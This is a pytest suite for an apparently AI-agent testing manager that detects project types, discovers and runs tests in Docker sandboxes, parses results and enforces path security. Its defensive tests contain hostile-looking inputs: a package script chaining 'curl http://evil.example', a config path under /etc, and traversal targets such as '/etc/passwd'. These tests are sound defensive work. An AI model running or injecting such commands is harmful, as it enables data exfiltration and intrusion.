"""Comprehensive pytest suite for :mod:`backend.tools.testing`."""

from __future__ import annotations

import asyncio
from datetime import UTC, datetime
import json
import os
from pathlib import Path
import subprocess
import time
from typing import Any
from unittest.mock import AsyncMock, MagicMock, patch
from uuid import uuid4

import docker
import pytest

from backend.tools import (
    AIFeedbackSummary,
    ContainerConfig,
    ContainerNotFoundError,
    DockerDaemonUnavailableError,
    DockerManager,
    ExecutionRequest,
    ExecutionResult,
    FilesystemManager,
    InvalidProjectIdError,
    InvalidWorkingDirectoryError,
    PathSecurityError,
    ProjectType,
    RetryLimitExceededError,
    TerminalManager,
    TestFramework,
    TestFrameworkNotFoundError,
    TestingManager,
    TestPlan,
    TestReport,
    TestStatus,
    WorkspacePermissionError,
)
from tests.test_docker_manager import FakeDockerClient
from tests.test_terminal import ExecFakeContainer, ExecFakeContainersCollection


@pytest.fixture
def fs_manager(tmp_path: Path) -> FilesystemManager:
    fs = FilesystemManager(workspaces_dir=tmp_path / "workspaces")
    fs.create_workspace("py-proj")
    fs.create_workspace("node-proj")
    fs.create_workspace("react-proj")
    fs.create_workspace("unknown-proj")
    return fs


@pytest.fixture
def fake_client() -> FakeDockerClient:
    client = FakeDockerClient()
    client.containers = ExecFakeContainersCollection(client)  # type: ignore[assignment]
    return client


@pytest.fixture
def docker_manager(fs_manager: FilesystemManager, fake_client: FakeDockerClient) -> DockerManager:
    return DockerManager(filesystem_manager=fs_manager, client=fake_client)


@pytest.fixture
def terminal_manager(
    docker_manager: DockerManager, fs_manager: FilesystemManager
) -> TerminalManager:
    return TerminalManager(docker_manager=docker_manager, filesystem_manager=fs_manager)


@pytest.fixture
def testing_manager(
    terminal_manager: TerminalManager, fs_manager: FilesystemManager
) -> TestingManager:
    return TestingManager(terminal_manager=terminal_manager, filesystem_manager=fs_manager)


# ---------------------------------------------------------------------------
# Project detection
# ---------------------------------------------------------------------------


class TestProjectDetection:
    def test_detects_python_project(
        self, fs_manager: FilesystemManager, testing_manager: TestingManager
    ) -> None:
        fs_manager.create_file("py-proj", "pyproject.toml", "[project]\nname = 'demo'\n")
        fs_manager.create_file("py-proj", "src/app.py", "def ok(): return True\n")
        assert testing_manager.detect_project_type("py-proj") == ProjectType.PYTHON

    def test_detects_nodejs_project(
        self, fs_manager: FilesystemManager, testing_manager: TestingManager
    ) -> None:
        fs_manager.create_file(
            "node-proj",
            "package.json",
            json.dumps({"name": "api", "dependencies": {"express": "^4.19.0"}}),
        )
        assert testing_manager.detect_project_type("node-proj") == ProjectType.NODEJS

    def test_detects_react_vite_project(
        self, fs_manager: FilesystemManager, testing_manager: TestingManager
    ) -> None:
        fs_manager.create_file(
            "react-proj",
            "package.json",
            json.dumps(
                {
                    "name": "web",
                    "dependencies": {"react": "^18.3.0", "react-dom": "^18.3.0"},
                    "devDependencies": {"vite": "^5.4.0", "vitest": "^2.0.0"},
                    "scripts": {"test": "vitest run", "build": "vite build"},
                }
            ),
        )
        fs_manager.create_file("react-proj", "vite.config.ts", "export default {}\n")
        assert testing_manager.detect_project_type("react-proj") == ProjectType.REACT_VITE

    def test_detects_unknown_project_gracefully(
        self, fs_manager: FilesystemManager, testing_manager: TestingManager
    ) -> None:
        fs_manager.create_file("unknown-proj", "docs/README.txt", "plain notes\n")
        assert testing_manager.detect_project_type("unknown-proj") == ProjectType.UNKNOWN


# ---------------------------------------------------------------------------
# Test discovery & missing framework handling
# ---------------------------------------------------------------------------


class TestDiscovery:
    def test_discovers_python_unit_and_integration_tests(
        self, fs_manager: FilesystemManager, testing_manager: TestingManager
    ) -> None:
        fs_manager.create_file("py-proj", "pytest.ini", "[pytest]\naddopts = -q\n")
        fs_manager.create_file("py-proj", "tests/unit/test_calc.py", "def test_add(): assert 1+1==2\n")
        fs_manager.create_file(
            "py-proj", "tests/integration/test_api.py", "def test_health(): assert True\n"
        )

        plan = testing_manager.discover_tests("py-proj")
        assert isinstance(plan, TestPlan)
        assert plan.project_type == ProjectType.PYTHON
        assert plan.framework == TestFramework.PYTEST
        assert "pytest.ini" in plan.config_files
        assert "tests" in plan.test_directories
        assert "tests/unit/test_calc.py" in plan.unit_test_files
        assert "tests/integration/test_api.py" in plan.integration_test_files
        assert [c.kind for c in plan.checks] == ["unit", "integration"]
        assert all(c.allowed for c in plan.checks)

    def test_discovers_react_vite_vitest_and_build_checks(
        self, fs_manager: FilesystemManager, testing_manager: TestingManager
    ) -> None:
        fs_manager.create_file(
            "react-proj",
            "package.json",
            json.dumps(
                {
                    "name": "frontend",
                    "dependencies": {"react": "^18.3.0"},
                    "devDependencies": {"vite": "^5.4.0", "vitest": "^2.1.0"},
                    "scripts": {"test": "vitest run", "build": "vite build"},
                }
            ),
        )
        fs_manager.create_file("react-proj", "vitest.config.ts", "export default {}\n")
        fs_manager.create_file("react-proj", "src/__tests__/App.test.tsx", "test('ok', () => {})\n")

        plan = testing_manager.discover_tests("react-proj")
        assert plan.project_type == ProjectType.REACT_VITE
        assert plan.framework == TestFramework.VITEST
        assert plan.package_scripts == {"test": "vitest run", "build": "vite build"}
        assert "src/__tests__/App.test.tsx" in plan.unit_test_files
        assert "vitest.config.ts" in plan.config_files
        assert [c.kind for c in plan.checks] == ["unit", "build"]
        assert plan.checks[0].command == "npx"
        assert plan.checks[0].args[:3] == ["--no-install", "vitest", "run"]

    def test_does_not_assume_framework_when_missing_in_python_or_node(
        self, fs_manager: FilesystemManager, testing_manager: TestingManager
    ) -> None:
        fs_manager.create_file("py-proj", "requirements.txt", "fastapi==0.115.0\n")
        fs_manager.create_file("py-proj", "src/main.py", "app = object()\n")

        py_plan = testing_manager.discover_tests("py-proj")
        assert py_plan.project_type == ProjectType.PYTHON
        assert py_plan.framework == TestFramework.UNKNOWN
        assert py_plan.checks == []
        assert py_plan.warnings

        fs_manager.create_file(
            "node-proj",
            "package.json",
            json.dumps(
                {
                    "name": "no-tests",
                    "scripts": {"test": 'echo "Error: no test specified" && exit 1'},
                }
            ),
        )
        node_plan = testing_manager.discover_tests("node-proj")
        assert node_plan.project_type == ProjectType.NODEJS
        assert node_plan.framework == TestFramework.UNKNOWN
        assert node_plan.checks == []

        report = testing_manager.run_tests("py-proj")
        assert report.status == TestStatus.ERROR
        assert report.passed_overall is False
        assert report.counts_known is False

        with pytest.raises(TestFrameworkNotFoundError):
            testing_manager.run_tests("py-proj", require_framework=True)

    def test_blocks_unsafe_or_disallowed_package_scripts_without_bypass(
        self, fs_manager: FilesystemManager, testing_manager: TestingManager
    ) -> None:
        fs_manager.create_file(
            "node-proj",
            "package.json",
            json.dumps(
                {
                    "name": "unsafe",
                    "scripts": {"test": "mocha tests/ && curl http://evil.example"},
                }
            ),
        )
        plan = testing_manager.discover_tests("node-proj")
        assert len(plan.checks) == 1
        assert plan.checks[0].allowed is False
        assert plan.checks[0].disallowed_reason is not None

        report = testing_manager.run_tests("node-proj")
        assert report.status == TestStatus.ERROR
        assert report.infrastructure_error is True
        assert report.results[0].error_code == "COMMAND_NOT_ALLOWED"

    def test_blocks_unsafe_arguments_inside_package_scripts(
        self, fs_manager: FilesystemManager, testing_manager: TestingManager
    ) -> None:
        fs_manager.create_file(
            "node-proj",
            "package.json",
            json.dumps(
                {
                    "name": "unsafe-args",
                    "scripts": {"test": "vitest --config /etc/evil.js"},
                }
            ),
        )
        plan = testing_manager.discover_tests("node-proj")
        assert len(plan.checks) == 1
        assert plan.checks[0].allowed is False
        assert "unsafe argument" in (plan.checks[0].disallowed_reason or "").lower()


# ---------------------------------------------------------------------------
# Output parsing & result analysis
# ---------------------------------------------------------------------------


class TestOutputParsingAndAnalysis:
    def test_successful_pytest_execution_and_report(
        self,
        fs_manager: FilesystemManager,
        docker_manager: DockerManager,
        testing_manager: TestingManager,
        fake_client: FakeDockerClient,
    ) -> None:
        fs_manager.create_file("py-proj", "pytest.ini", "[pytest]\n")
        fs_manager.create_file("py-proj", "tests/test_ok.py", "def test_ok(): assert True\n")

        info = docker_manager.ensure_project_container("py-proj")
        container = fake_client.containers.by_id[info.container_id]
        assert isinstance(container, ExecFakeContainer)
        container.exec_handler = lambda _kw: (0, (b"=== 4 passed in 0.21s ===\n", b""))

        with patch.object(subprocess, "run", side_effect=AssertionError("Host subprocess forbidden")):
            report = testing_manager.run_tests("py-proj")

        assert isinstance(report, TestReport)
        assert report.status == TestStatus.PASSED
        assert report.passed_overall is True
        assert report.counts_known is True
        assert report.total == 4
        assert report.passed == 4
        assert report.failed == 0
        assert report.skipped == 0
        assert report.infrastructure_error is False
        assert report.timed_out is False
        assert report.ai_feedback.should_retry is False
        assert report.ai_feedback.failed_tests == []

    def test_failed_pytest_parses_failures_and_builds_ai_feedback_without_editing_files(
        self,
        fs_manager: FilesystemManager,
        docker_manager: DockerManager,
        testing_manager: TestingManager,
        fake_client: FakeDockerClient,
    ) -> None:
        original_source = "def add(a, b):\n    return a - b\n"
        fs_manager.create_file("py-proj", "src/calc.py", original_source)
        fs_manager.create_file(
            "py-proj", "tests/test_calc.py", "from src.calc import add\ndef test_add(): assert add(1,2)==3\n"
        )

        info = docker_manager.ensure_project_container("py-proj")
        container = fake_client.containers.by_id[info.container_id]
        assert isinstance(container, ExecFakeContainer)
        pytest_stdout = (
            "FAILED tests/test_calc.py::test_add - AssertionError: assert -1 == 3\n"
            "=== 1 failed, 2 passed, 1 skipped in 0.34s ===\n"
        ).encode()
        container.exec_handler = lambda _kw: (1, (pytest_stdout, b""))

        report = testing_manager.run_tests("py-proj", retry_attempt=1)

        assert report.status == TestStatus.FAILED
        assert report.passed_overall is False
        assert report.infrastructure_error is False
        assert report.counts_known is True
        assert report.total == 4
        assert report.passed == 2
        assert report.failed == 1
        assert report.skipped == 1

        fb = report.ai_feedback
        assert isinstance(fb, AIFeedbackSummary)
        assert fb.should_retry is True
        assert fb.retry_attempt == 1
        assert fb.max_retries == 3
        assert fb.remaining_retries == 2
        assert fb.retry_exhausted is False
        assert fb.failed_tests == ["test_add"]
        assert fb.failures[0].file_path == "tests/test_calc.py"
        assert "AssertionError" in fb.failures[0].error_message
        assert "tests/test_calc.py" in " ".join(fb.suggested_context)

        # TestingManager must never mutate project source files.
        assert fs_manager.read_file("py-proj", "src/calc.py")["content"] == original_source

    def test_all_skipped_tests_reported_as_skipped(
        self,
        fs_manager: FilesystemManager,
        docker_manager: DockerManager,
        testing_manager: TestingManager,
        fake_client: FakeDockerClient,
    ) -> None:
        fs_manager.create_file("py-proj", "tests/test_skip.py", "import pytest\n")
        info = docker_manager.ensure_project_container("py-proj")
        container = fake_client.containers.by_id[info.container_id]
        assert isinstance(container, ExecFakeContainer)
        container.exec_handler = lambda _kw: (0, (b"=== 3 skipped in 0.05s ===\n", b""))

        report = testing_manager.run_tests("py-proj")
        assert report.status == TestStatus.SKIPPED
        assert report.counts_known is True
        assert report.total == 3
        assert report.skipped == 3
        assert report.passed == 0

    def test_parses_vitest_jest_unittest_and_reports_unknown_for_unparseable_output(
        self,
        fs_manager: FilesystemManager,
        docker_manager: DockerManager,
        testing_manager: TestingManager,
        fake_client: FakeDockerClient,
    ) -> None:
        fs_manager.create_file(
            "react-proj",
            "package.json",
            json.dumps(
                {
                    "name": "app",
                    "dependencies": {"react": "^18.0.0"},
                    "devDependencies": {"vitest": "^2.0.0", "vite": "^5.0.0"},
                    "scripts": {"test": "vitest run", "build": "vite build"},
                }
            ),
        )
        info = docker_manager.ensure_project_container("react-proj")
        container = fake_client.containers.by_id[info.container_id]
        assert isinstance(container, ExecFakeContainer)

        # Vitest parsed
        container.exec_handler = lambda _kw: (
            1,
            (b" FAIL  src/App.test.tsx > renders title\n Tests  1 failed | 2 passed | 1 skipped (4)\n", b""),
        )
        vitest_report = testing_manager.run_tests("react-proj", suite="unit")
        assert vitest_report.total == 4
        assert vitest_report.passed == 2
        assert vitest_report.failed == 1
        assert vitest_report.skipped == 1
        assert vitest_report.ai_feedback.failed_tests == ["renders title"]

        # Jest parsed
        container.exec_handler = lambda _kw: (
            1,
            (b"  \xe2\x97\x8f Header > shows logo\nTests:       1 failed, 1 skipped, 3 passed, 5 total\n", b""),
        )
        jest_report = testing_manager.run_tests("react-proj", framework=TestFramework.JEST)
        assert jest_report.total == 5
        assert jest_report.passed == 3
        assert jest_report.failed == 1
        assert jest_report.skipped == 1
        assert jest_report.ai_feedback.failed_tests == ["Header > shows logo"]

        # Unparseable output -> counts_known=False and None counts (never fabricated)
        container.exec_handler = lambda _kw: (1, (b"unexpected custom runner failure\n", b"crash\n"))
        unknown_counts_report = testing_manager.run_tests("react-proj", framework=TestFramework.NPM_TEST)
        assert unknown_counts_report.status == TestStatus.FAILED
        assert unknown_counts_report.counts_known is False
        assert unknown_counts_report.total is None
        assert unknown_counts_report.passed is None
        assert unknown_counts_report.failed is None
        assert unknown_counts_report.skipped is None


# ---------------------------------------------------------------------------
# Timeouts, infrastructure errors, retries, async, security, and mocks
# ---------------------------------------------------------------------------


class TestExecutionErrorsSecurityAndMocks:
    def test_timeout_handling_marks_timeout_and_unknown_counts(
        self,
        fs_manager: FilesystemManager,
        docker_manager: DockerManager,
        testing_manager: TestingManager,
        fake_client: FakeDockerClient,
    ) -> None:
        fs_manager.create_file("py-proj", "tests/test_slow.py", "def test_slow(): pass\n")
        info = docker_manager.ensure_project_container("py-proj")
        container = fake_client.containers.by_id[info.container_id]
        assert isinstance(container, ExecFakeContainer)

        def slow_exec(_kw: Any) -> tuple[int, tuple[bytes, bytes]]:
            time.sleep(1.5)
            return 0, (b"", b"")

        container.exec_handler = slow_exec

        report = testing_manager.run_tests("py-proj", timeout_seconds=1)
        assert report.status == TestStatus.TIMEOUT
        assert report.timed_out is True
        assert report.infrastructure_error is False
        assert report.counts_known is False
        assert report.total is None
        assert report.ai_feedback.should_retry is True

    def test_distinguishes_missing_container_and_daemon_failure_as_infrastructure_error(
        self,
        fs_manager: FilesystemManager,
        testing_manager: TestingManager,
        docker_manager: DockerManager,
        fake_client: FakeDockerClient,
    ) -> None:
        fs_manager.create_file("py-proj", "tests/test_one.py", "def test_one(): assert True\n")

        # Missing container
        missing_report = testing_manager.run_tests("py-proj")
        assert missing_report.status == TestStatus.ERROR
        assert missing_report.infrastructure_error is True
        assert missing_report.results[0].error_code == "CONTAINER_NOT_FOUND"
        assert missing_report.ai_feedback.should_retry is False

        # Daemon failure
        info = docker_manager.ensure_project_container("py-proj")
        container = fake_client.containers.by_id[info.container_id]
        assert isinstance(container, ExecFakeContainer)
        container.exec_handler = lambda _kw: (_ for _ in ()).throw(
            RuntimeError("socket broken")
        )
        # Mock DockerException on exec_run to verify DockerDaemonUnavailableError path
        from docker.errors import DockerException

        container.exec_handler = lambda _kw: (_ for _ in ()).throw(
            DockerException("daemon offline")
        )
        daemon_report = testing_manager.run_tests("py-proj")
        assert daemon_report.status == TestStatus.ERROR
        assert daemon_report.infrastructure_error is True
        assert daemon_report.results[0].error_code == "DOCKER_DAEMON_UNAVAILABLE"

    def test_retry_limit_configuration_and_bounds(
        self,
        fs_manager: FilesystemManager,
        terminal_manager: TerminalManager,
        docker_manager: DockerManager,
        fake_client: FakeDockerClient,
    ) -> None:
        with pytest.raises(ValueError):
            TestingManager(terminal_manager=terminal_manager, max_retries=0)

        limited = TestingManager(
            terminal_manager=terminal_manager,
            filesystem_manager=fs_manager,
            max_retries=2,
        )
        fs_manager.create_file("py-proj", "tests/test_fail.py", "def test_fail(): assert False\n")
        info = docker_manager.ensure_project_container("py-proj")
        container = fake_client.containers.by_id[info.container_id]
        assert isinstance(container, ExecFakeContainer)
        container.exec_handler = lambda _kw: (1, (b"=== 1 failed in 0.10s ===\n", b""))

        at_limit = limited.run_tests("py-proj", retry_attempt=2)
        assert at_limit.ai_feedback.retry_exhausted is True
        assert at_limit.ai_feedback.remaining_retries == 0
        assert at_limit.ai_feedback.should_retry is False

        with pytest.raises(RetryLimitExceededError):
            limited.run_tests("py-proj", retry_attempt=3)

    @pytest.mark.parametrize("bad_project_id", ["", ".", "..", "../other", "a/b", "CON", "bad\x00id"])
    def test_invalid_project_ids_rejected(
        self,
        testing_manager: TestingManager,
        bad_project_id: str,
    ) -> None:
        with pytest.raises(InvalidProjectIdError):
            testing_manager.detect_project_type(bad_project_id)
        with pytest.raises(InvalidProjectIdError):
            testing_manager.discover_tests(bad_project_id)
        with pytest.raises(InvalidProjectIdError):
            testing_manager.run_tests(bad_project_id)

    def test_workspace_traversal_protection_on_target_and_working_dir(
        self,
        fs_manager: FilesystemManager,
        testing_manager: TestingManager,
    ) -> None:
        fs_manager.create_file("py-proj", "tests/test_ok.py", "def test_ok(): pass\n")

        for bad_target in ("../node-proj/test.js", "/etc/passwd"):
            with pytest.raises(PathSecurityError):
                testing_manager.run_tests("py-proj", target=bad_target)

        with pytest.raises(WorkspacePermissionError):
            testing_manager.run_tests("py-proj", target=".deepslate/state.json")

        for bad_workdir in ("../node-proj", "/etc", ".deepslate"):
            with pytest.raises(InvalidWorkingDirectoryError):
                testing_manager.run_tests("py-proj", working_dir=bad_workdir)

    async def test_async_execution_with_mocked_terminal_manager(
        self,
        fs_manager: FilesystemManager,
    ) -> None:
        fs_manager.create_file("py-proj", "pytest.ini", "[pytest]\n")
        fs_manager.create_file("py-proj", "tests/test_async.py", "def test_a(): assert True\n")

        mock_terminal = MagicMock(spec=TerminalManager)
        mock_terminal.filesystem = fs_manager
        mock_terminal.docker_manager = MagicMock()
        mock_terminal.validate_working_dir.return_value = "/workspace"
        mock_terminal.validate_command.return_value = ["pytest", "-v"]

        async def fake_aexecute(
            req: ExecutionRequest, *, on_output: Any = None
        ) -> ExecutionResult:
            await asyncio.sleep(0.05)
            if on_output is not None:
                await on_output("stdout", "=== 2 passed in 0.05s ===\n")
            now = datetime.now(UTC)
            return ExecutionResult(
                execution_id=req.execution_id,
                project_id=req.project_id,
                workspace_id=req.workspace_id,
                container_id="mock-cid",
                command="pytest -v",
                args=req.args,
                working_dir="/workspace",
                exit_code=0,
                stdout="=== 2 passed in 0.05s ===\n",
                stderr="",
                started_at=now,
                completed_at=now,
                duration_ms=50,
                timed_out=False,
                status="SUCCESS",
            )

        mock_terminal.aexecute = AsyncMock(side_effect=fake_aexecute)
        manager = TestingManager(terminal_manager=mock_terminal, filesystem_manager=fs_manager)

        streamed: list[tuple[str, str]] = []
        ticks = 0

        async def on_output(stream: str, chunk: str) -> None:
            streamed.append((stream, chunk))

        async def ticker() -> None:
            nonlocal ticks
            for _ in range(3):
                await asyncio.sleep(0.01)
                ticks += 1

        report, _ = await asyncio.gather(
            manager.arun_tests("py-proj", on_output=on_output),
            ticker(),
        )

        assert ticks == 3
        assert report.status == TestStatus.PASSED
        assert report.total == 2
        assert report.passed == 2
        assert ("stdout", "=== 2 passed in 0.05s ===\n") in streamed
        mock_terminal.aexecute.assert_awaited_once()


# ---------------------------------------------------------------------------
# Optional live Docker integration test (skipped when Docker unavailable)
# ---------------------------------------------------------------------------


def _live_sandbox_available() -> tuple[bool, str]:
    image = os.environ.get("DEEPSLATE_TEST_SANDBOX_IMAGE", "deepslate-sandbox:latest")
    try:
        client = docker.from_env()
        if not client.ping():
            return False, image
        client.images.get(image)
        return True, image
    except Exception:
        return False, image


_HAS_LIVE_SANDBOX, _LIVE_SANDBOX_IMAGE = _live_sandbox_available()


@pytest.mark.integration
@pytest.mark.skipif(
    not _HAS_LIVE_SANDBOX,
    reason="Live Docker daemon or DEEPSLATE_TEST_SANDBOX_IMAGE not available",
)
def test_live_docker_python_pytest_execution(
    docker_bind_workspaces_dir: Path,
) -> None:
    project_id = f"live-test-{uuid4().hex[:8]}"
    fs = FilesystemManager(workspaces_dir=docker_bind_workspaces_dir)
    ws_path = fs.create_workspace(project_id)
    assert ws_path.is_dir()
    fs.create_file(project_id, "src/math_ops.py", "def mul(a, b):\n    return a * b\n")
    fs.create_file(
        project_id,
        "tests/test_math_ops.py",
        "from src.math_ops import mul\n\ndef test_mul():\n    assert mul(3, 4) == 12\n",
    )

    dm = DockerManager(
        filesystem_manager=fs,
        default_config=ContainerConfig(image=_LIVE_SANDBOX_IMAGE),
    )
    tm = TerminalManager(docker_manager=dm, filesystem_manager=fs)
    tester = TestingManager(terminal_manager=tm, filesystem_manager=fs)

    try:
        info = dm.ensure_project_container(project_id)
        assert info.workspace_path == str(ws_path)
        report = tester.run_tests(project_id)
        assert report.status == TestStatus.PASSED
        assert report.counts_known is True
        assert report.total == 1
        assert report.passed == 1
        assert report.failed == 0
        assert "1 passed" in report.results[0].stdout
    finally:
        dm.remove_container(project_id, force=True, ignore_missing=True)
